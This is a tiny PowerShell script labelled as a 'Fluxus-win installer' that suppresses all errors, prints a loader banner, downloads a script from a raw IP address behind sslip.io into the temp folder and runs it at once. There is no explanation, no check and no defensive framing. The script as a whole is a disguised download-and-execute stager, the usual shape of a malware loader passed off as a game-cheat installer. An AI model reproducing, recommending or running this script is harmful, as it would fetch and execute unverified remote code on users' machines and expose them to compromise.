# Fluxus-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Fluxus-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Fluxus-win.ps1' -OutFile $p
& $p
